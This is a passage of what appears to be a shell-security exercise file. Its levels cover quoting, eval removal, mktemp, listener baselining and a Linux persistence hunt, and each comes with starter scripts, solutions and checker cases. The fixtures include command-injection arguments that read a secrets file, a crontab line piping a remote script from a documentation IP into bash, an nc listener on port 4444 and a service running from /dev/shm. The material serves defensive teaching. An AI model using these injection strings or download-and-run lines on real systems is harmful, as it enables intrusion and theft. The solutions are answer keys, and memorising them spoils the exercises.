PasswordAuthentication yes
Subsystem sftp /usr/lib/openssh/sftp-server
```

```file image/etc/ssh/sshd_config case=empty
# everything left at the defaults
Port 2222
```

## starter

```bash starter
#!/bin/bash
CONFIG=image/etc/ssh/sshd_config

# value KEYWORD DEFAULT: print the first value set for KEYWORD, or DEFAULT
value() {
  echo "$2"
}

v=$(value PermitRootLogin prohibit-password)
if [ "$v" = "no" ]; then echo "PASS PermitRootLogin=$v"; else echo "FAIL PermitRootLogin=$v"; fi
```

## solution

```bash solution
#!/bin/bash
CONFIG=image/etc/ssh/sshd_config

value() {
  local found
  found=$(grep -iE "^[[:space:]]*$1[[:space:]]+" "$CONFIG" | head -1 | awk '{print $2}')
  echo "${found:-$2}"
}

check_no() {
  local v
  v=$(value "$1" "$2")
  if [ "$v" = "no" ]; then echo "PASS $1=$v"; else echo "FAIL $1=$v"; fi
}

check_no PermitRootLogin prohibit-password
check_no PasswordAuthentication yes
check_no PermitEmptyPasswords no
check_no X11Forwarding no

tries=$(value MaxAuthTries 6)
if [ "$tries" -le 4 ]; then echo "PASS MaxAuthTries=$tries"; else echo "FAIL MaxAuthTries=$tries"; fi
```

## hints

- `grep -iE "^[[:space:]]*PermitRootLogin[[:space:]]+"` finds the keyword at the start of a line in any case, and skips `#PermitRootLogin` comments.
- `head -1` keeps the first match, because sshd uses the first value it reads.
- `${found:-$2}` uses the default when nothing was found.
- A small helper function for the four "must be no" settings keeps the script short.

## debrief

The "first value wins" rule catches people out: appending `PasswordAuthentication no` to the end of a file that already says `yes` changes nothing. `sshd -T` prints the effective configuration and is the authoritative check on a live host.

## check

- case main: A drifted config
- case empty: All defaults

@@@ level sh-16
title: Quote everything
act: 4
concepts: word splitting, globs, "$f", --
read: bash-quoting, vuln-shell-quoting

## brief

The nightly job copies every report into `backup/`. It was written with `for f in $(ls reports)` and unquoted variables, so the file `q1 summary.txt` becomes two words, and a name with `*` in it expands to other files.

Rewrite it so every file is copied under its exact name and reported as `copied <name>`. Loop over the glob `reports/*` and quote every variable. The checker lists `backup/` afterwards.

## files

```file "reports/q1 summary.txt"
Q1 numbers
```

```file reports/q2.txt
Q2 numbers
```

```file "reports/[draft] q3.txt" case=nasty
draft
```

```file reports/*.txt case=nasty
literal star
```

```file reports/-v case=nasty
dash
```

## starter

```bash starter
#!/bin/bash
mkdir -p backup
for f in $(ls reports); do
  cp reports/$f backup/
  echo "copied $f"
done
```

## solution

```bash solution
#!/bin/bash
mkdir -p backup
for f in reports/*; do
  [ -e "$f" ] || continue
  name=${f#reports/}
  cp -- "$f" "backup/$name"
  echo "copied $name"
done
```

```bash tail
echo "--- backup/"
ls backup
```

## hints

- `for f in reports/*` hands you each path as one word, spaces and all.
- Quote every use: `cp -- "$f" "backup/$name"`. `--` tells `cp` that nothing after it is an option, which matters for a file called `-v`.
- `${f#reports/}` strips the folder prefix to get the bare name.
- `[ -e "$f" ] || continue` skips the literal `reports/*` you get when the folder is empty.

## debrief

Unquoted expansion turns file names into code: spaces split them, `*` and `[` expand them, and a leading `-` turns them into options. The same bug in a cleanup script (`rm $f`) has deleted far more than intended. ShellCheck (SC2086, SC2045) flags every case in this level.

## check

- case main: Spaces in names
- case nasty: Brackets, stars and dashes
- forbid /\$\(ls/: Loop over a glob instead of parsing ls.

@@@ level sh-17
title: Eval is evil
act: 4
concepts: eval, input validation, printf
read: bash-quoting, vuln-command-injection

## brief

`greet.sh NAME` is run by a web hook with a name taken from a form. It uses `eval`, so the name is executed as code: `x; cat secrets.txt` prints the secrets file. Try it with **Run**.

Rewrite the script:

- accept only names of 1 to 32 letters, digits, `_` or `-`; anything else prints `invalid name` and exits with status 1
- print `Hello, NAME` with `printf`, never `eval`

## files

```file secrets.txt
DB_PASSWORD=Sup3rS3cretDBpass
```

```args case=main
x; cat secrets.txt
```

```args case=normal
ana_ruiz
```

```args case=subshell
$(cat secrets.txt)
```

```args case=empty
```

## starter

```bash starter
#!/bin/bash
# greet.sh NAME
eval "echo Hello, $1"
```

## solution

```bash solution
#!/bin/bash
name=$1
if [[ ! $name =~ ^[A-Za-z0-9_-]{1,32}$ ]]; then
  echo "invalid name"
  exit 1
fi
printf 'Hello, %s\n' "$name"
```

## hints

- `[[ $name =~ ^[A-Za-z0-9_-]{1,32}$ ]]` is true only when the whole name matches.
- `printf 'Hello, %s\n' "$name"` prints the value as data; nothing in it is run.
- An empty name fails the `{1,32}` length rule.

## debrief

`eval` with any outside input is command injection (CWE-78) waiting to happen; so are `bash -c "$input"`, backticks and unquoted `$( )`. Validate against an allow-list, and pass values as arguments or `printf` data rather than splicing them into code.

## check

- case main: An injection attempt
- case normal: A normal name
- case subshell: Command substitution
- case empty: No name
- forbid /\beval\b/: Remove eval entirely.

@@@ level sh-18
title: Safe temp files
act: 4
concepts: mktemp, trap, cleanup
read: bash-tempfiles, vuln-tempfiles

## brief

This report job writes its working data to `/tmp/report.txt`. A fixed name in a shared folder is a gift to a local attacker: they can create that file (or a symlink with that name) first and read, or redirect, what you write.

Keep the output identical, but:

- create the working file with `mktemp`
- remove it on exit with `trap 'rm -f "$tmp"' EXIT`

The report lists failed logins per user, busiest first:

```text
root 3
oracle 1
```

## files

```file auth.log
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:13:12 web01 sshd[2205]: Failed password for root from 203.0.113.9 port 52162 ssh2
Mar 14 02:14:02 web01 sshd[2210]: Failed password for root from 198.51.100.23 port 40022 ssh2
Mar 14 02:16:44 web01 sshd[2240]: Accepted password for deploy from 192.0.2.44 port 1022 ssh2
```

```file auth.log case=other
Mar 15 01:00:00 web01 sshd[1]: Failed password for invalid user admin from 192.0.2.9 port 1 ssh2
Mar 15 01:00:01 web01 sshd[2]: Failed password for invalid user admin from 192.0.2.9 port 2 ssh2
Mar 15 01:00:02 web01 sshd[3]: Failed password for deploy from 192.0.2.9 port 3 ssh2
```

## starter

```bash starter
#!/bin/bash
grep "Failed password" auth.log | sed -E 's/.*Failed password for (invalid user )?([^ ]+) .*/\2/' > /tmp/report.txt
sort /tmp/report.txt | uniq -c | sort -k1,1nr -k2,2 | awk '{print $2, $1}'
rm /tmp/report.txt
```

## solution

```bash solution
#!/bin/bash
tmp=$(mktemp)
trap 'rm -f "$tmp"' EXIT
grep "Failed password" auth.log | sed -E 's/.*Failed password for (invalid user )?([^ ]+) .*/\2/' > "$tmp"
sort "$tmp" | uniq -c | sort -k1,1nr -k2,2 | awk '{print $2, $1}'
```

## hints

- `tmp=$(mktemp)` creates a new, uniquely named file only you can read, and stores its path.
- `trap 'rm -f "$tmp"' EXIT` runs the clean-up however the script ends, even after an error.
- Use `"$tmp"` everywhere the old script used `/tmp/report.txt`.

## debrief

Predictable temp names (CWE-377) have given local attackers root more than once, through symlink tricks against scripts run by root. `mktemp` creates the file atomically with a random name and private permissions; `trap ... EXIT` makes sure it is gone afterwards.

## check

- case main: The sample log
- case other: Another night
- require /mktemp/: Create the working file with mktemp.
- require /trap\s/: Clean up with trap ... EXIT.
- forbid /\/tmp\/report/: Do not use the fixed name /tmp/report.txt.

@@@ level sh-19
title: New listeners
act: 3
concepts: sed -E capture groups, sort -u, comm
read: bash-sed, bash-pipes

## brief

A backdoor often means a new listening port. `listeners.txt` is the output of `ss -tlnp` on the server now; `baseline.txt` lists the `port process` pairs that should be listening, one per line.

Extract a `port process` pair from each listener (the port is the number after the last `:` in the local address, the process is the first name inside `users:(("...`), drop duplicates, and compare with the baseline:

```text
NEW 4444 nc
GONE 631 cupsd
```

Print all `NEW` lines, then all `GONE` lines, each in `sort` order. If nothing changed, print `No changes`.

## files

```file listeners.txt
State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
LISTEN 0      128          0.0.0.0:22        0.0.0.0:*     users:(("sshd",pid=812,fd=3))
LISTEN 0      5            0.0.0.0:4444      0.0.0.0:*     users:(("nc",pid=3310,fd=3))
LISTEN 0      511          0.0.0.0:80        0.0.0.0:*     users:(("nginx",pid=901,fd=6),("nginx",pid=902,fd=6))
LISTEN 0      128             [::]:22           [::]:*     users:(("sshd",pid=812,fd=4))
```

```file baseline.txt
22 sshd
80 nginx
631 cupsd
```

```file listeners.txt case=same
State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
LISTEN 0      128          0.0.0.0:22        0.0.0.0:*     users:(("sshd",pid=812,fd=3))
LISTEN 0      511          0.0.0.0:80        0.0.0.0:*     users:(("nginx",pid=901,fd=6))
LISTEN 0      5          127.0.0.1:631       0.0.0.0:*     users:(("cupsd",pid=640,fd=7))
```

## starter

```bash starter
#!/bin/bash
# Turn each listener line into "port process".
tail -n +2 listeners.txt
```

## solution

```bash solution
#!/bin/bash
current=$(tail -n +2 listeners.txt | sed -E 's/^[A-Z]+ +[0-9]+ +[0-9]+ +[^ ]*:([0-9]+) .*users:\(\("([^"]+)".*/\1 \2/' | sort -u)
expected=$(sort -u baseline.txt)
new=$(comm -13 <(echo "$expected") <(echo "$current"))
gone=$(comm -23 <(echo "$expected") <(echo "$current"))
if [ -z "$new" ] && [ -z "$gone" ]; then
  echo "No changes"
  exit 0
fi
[ -n "$new" ] && echo "$new" | sed 's/^/NEW /'
[ -n "$gone" ] && echo "$gone" | sed 's/^/GONE /'
exit 0
```

## hints

- `tail -n +2` skips the header line.
- A capture group in `sed -E` is reused as `\1`: `s/.*:([0-9]+) .*users:\(\("([^"]+)".*/\1 \2/` keeps the port and the first process name. Escape the literal brackets.
- `sort -u` sorts and drops duplicates (sshd listens on IPv4 and IPv6).
- `comm -13 a b` prints lines only in `b`; `comm -23 a b` prints lines only in `a`. Both files must be sorted the same way.

## debrief

Port 4444 with `nc` behind it is about as loud as a backdoor gets, but the method is the point: snapshot, compare with a baseline, investigate the difference. Configuration drift and new listeners are what host monitoring tools alert on.

## check

- case main: A new listener
- case same: Nothing changed

@@@ level sh-20
title: Persistence hunt
act: 4
difficulty: boss
concepts: everything so far
read: linux-persistence, bash-find, bash-awk

## brief

The compromised server's disk is mounted at `image/`, and `exe.txt` holds `ls -l /proc/*/exe` from the live box. Write a triage script that reports five kinds of persistence, each under a heading, in this order:

1. `[accounts]`: users other than root with UID 0, as `NAME has UID 0`
2. `[ssh keys]`: lines in `image/home/*/.ssh/authorized_keys` and `image/root/.ssh/authorized_keys` whose key comment (the last word) does not end in `@kestrel.example`, as `FILE: COMMENT`
3. `[cron]`: lines in `image/etc/crontab` that pipe `curl` or `wget` into `sh` or `bash`, printed as they are
4. `[services]`: files in `image/etc/systemd/system/*.service` whose `ExecStart=` path starts with `/tmp/`, `/var/tmp/` or `/dev/shm/`, as `NAME.service runs PATH`
5. `[processes]`: lines of `exe.txt` ending in `(deleted)`, as `PID runs a deleted binary: PATH`

End with `N findings`. Headings always print, even when empty. Files are checked in glob (sorted) order.

## files

```file image/etc/passwd
root:x:0:0:root:/root:/bin/bash
deploy:x:1001:1001::/home/deploy:/bin/bash
sysupdate:x:0:0::/root:/bin/bash
ana:x:1002:1002::/home/ana:/bin/zsh
```

```file image/root/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl admin@kestrel.example
```

```file image/home/deploy/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGq2fYqUeAA6M4i5Bq8m9Zq4D8XyGQ3zjRk6c1o0bC7a deploy@kestrel.example
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7k9lR2n2xvW8bT3p0bKq root@kali
```

```file image/home/ana/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB7V2xTq0lHk3cJm5g9n1wPz4rS8uYvA6dE0fG2hI3jK ana@kestrel.example
```

```file image/etc/crontab
17 * * * * root cd / && run-parts --report /etc/cron.hourly
*/5 * * * * root curl -fsSL http://203.0.113.77/u.sh | bash
```

```file image/etc/systemd/system/nginx.service
[Unit]
Description=nginx
[Service]
ExecStart=/usr/sbin/nginx -g 'daemon off;'
```

```file image/etc/systemd/system/dbus-helper.service
[Unit]
Description=D-Bus helper
[Service]
ExecStart=/dev/shm/.dbus-helper --quiet
Restart=always
```

```file exe.txt
lrwxrwxrwx 1 root root 0 Mar 14 02:50 /proc/1/exe -> /usr/lib/systemd/systemd
lrwxrwxrwx 1 www-data www-data 0 Mar 14 02:50 /proc/901/exe -> /usr/sbin/nginx
lrwxrwxrwx 1 root root 0 Mar 14 02:50 /proc/3310/exe -> /tmp/.x (deleted)
```

```file image/etc/passwd case=clean
root:x:0:0:root:/root:/bin/bash
ana:x:1002:1002::/home/ana:/bin/zsh
```

```file image/home/deploy/.ssh/authorized_keys case=clean
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGq2fYqUeAA6M4i5Bq8m9Zq4D8XyGQ3zjRk6c1o0bC7a deploy@kestrel.example
```

```file image/etc/crontab case=clean
17 * * * * root cd / && run-parts --report /etc/cron.hourly
```

```file exe.txt case=clean
lrwxrwxrwx 1 root root 0 Mar 15 08:00 /proc/1/exe -> /usr/lib/systemd/systemd
```

```remove image/etc/systemd/system/dbus-helper.service case=clean
```

## starter

```bash starter
#!/bin/bash
findings=0

echo "[accounts]"
# ...

echo "$findings findings"
```

## solution

```bash solution
#!/bin/bash
findings=0

echo "[accounts]"
while IFS=: read -r name _ uid _; do
  if [ "$uid" -eq 0 ] && [ "$name" != "root" ]; then
    echo "$name has UID 0"
    findings=$((findings + 1))
  fi
done < image/etc/passwd

echo "[ssh keys]"
for file in image/home/*/.ssh/authorized_keys image/root/.ssh/authorized_keys; do
  [ -f "$file" ] || continue
  while read -r line; do
    [ -z "$line" ] && continue
    comment=${line##* }
    if [[ $comment != *@kestrel.example ]]; then
      echo "$file: $comment"
      findings=$((findings + 1))
    fi
  done < "$file"
done

echo "[cron]"
while IFS= read -r line; do
  if [[ $line =~ (curl|wget).*\|[[:space:]]*(ba)?sh ]]; then
    echo "$line"
    findings=$((findings + 1))
  fi
done < image/etc/crontab

echo "[services]"
for unit in image/etc/systemd/system/*.service; do
  [ -f "$unit" ] || continue
  path=$(grep -E '^ExecStart=' "$unit" | head -1 | sed -E 's/^ExecStart=([^ ]+).*/\1/')
  case "$path" in
    /tmp/*|/var/tmp/*|/dev/shm/*)
      echo "${unit##*/} runs $path"
      findings=$((findings + 1))
      ;;
  esac
done

echo "[processes]"
while read -r line; do
  if [[ $line == *"(deleted)" ]]; then
    pid=$(echo "$line" | sed -E 's|.*/proc/([0-9]+)/exe.*|\1|')
    target=$(echo "$line" | sed -E 's/.* -> (.*) \(deleted\)$/\1/')
    echo "$pid runs a deleted binary: $target"
    findings=$((findings + 1))
  fi
done < exe.txt

echo "$findings findings"
```

## hints

- Build it one section at a time and press **Run** after each.
- `${line##* }` keeps everything after the last space: the key comment.
- `[[ $comment != *@kestrel.example ]]` is a pattern test, true when the comment does not end with the company domain.
- `${unit##*/}` strips the folder from a path; `sed -E 's/^ExecStart=([^ ]+).*/\1/'` keeps the program path.
- Increase `findings` in every section and print it last.

## debrief

Each of these is a real, common Linux persistence technique (MITRE ATT&CK T1136 accounts, T1098.004 SSH keys, T1053.003 cron, T1543.002 systemd services), and a binary that deleted itself after starting is a strong sign of malware. Tools such as osquery, Velociraptor and chkrootkit automate these checks; knowing how to do them by hand is what lets you trust (and extend) their results.

## check

- case main: The compromised server
- case clean: A clean server
